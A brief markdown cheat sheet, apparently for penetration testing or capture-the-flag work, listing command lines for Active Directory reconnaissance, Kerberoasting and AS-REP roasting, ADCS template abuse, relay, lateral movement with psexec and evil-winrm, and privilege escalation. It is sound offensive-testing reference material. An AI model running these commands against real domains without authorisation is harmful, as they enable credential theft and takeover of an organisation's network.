# Active Directory

1. Identify the domain, DC and reachable services:
   `nmap -sV -p 53,88,135,139,389,445,464,636,3268,5985,5986`.
2. Enumerate without credentials: `enum4linux-ng -A <dc>`, anonymous
   `ldapsearch`, `smbclient -L`, DNS SRV records.
3. With a low-privileged credential: `nxc smb/ldap <dc> -u user -p pass`, then
   BloodHound.
4. Look for the shortest proof: a readable share, an LDAP attribute, a
   Kerberoastable service account, an ADCS template, a local admin path.

## Kerberos

- `kerbrute userenum --dc <dc> -d <domain> users.txt`.
- `impacket-GetNPUsers <domain>/ -dc-ip <dc> -usersfile users.txt -no-pass`.
- `impacket-GetUserSPNs <domain>/user:pass -dc-ip <dc> -request`.
- Inspect tickets before assuming they are valid.

## ADCS / coercion / relay

- `certipy find -u user@domain -p pass -dc-ip <dc>`; inspect templates.
- Coercion/relay only when a relay target is proven.
- `bloodyAD` for targeted writes; `bloodhound-python` for paths.

## Lateral movement / privesc

- `nxc smb`/`winrm`, `impacket-psexec`/`wmiexec`/`smbexec`, `evil-winrm`.
- Local: `winPEASx64.exe` (`/opt/peass`) or `linpeas.sh`.
- Domain: ACL abuse, delegation, ADCS ESC1/8.
- Do not lock accounts; rate-limit sprays and keep a credential graph.
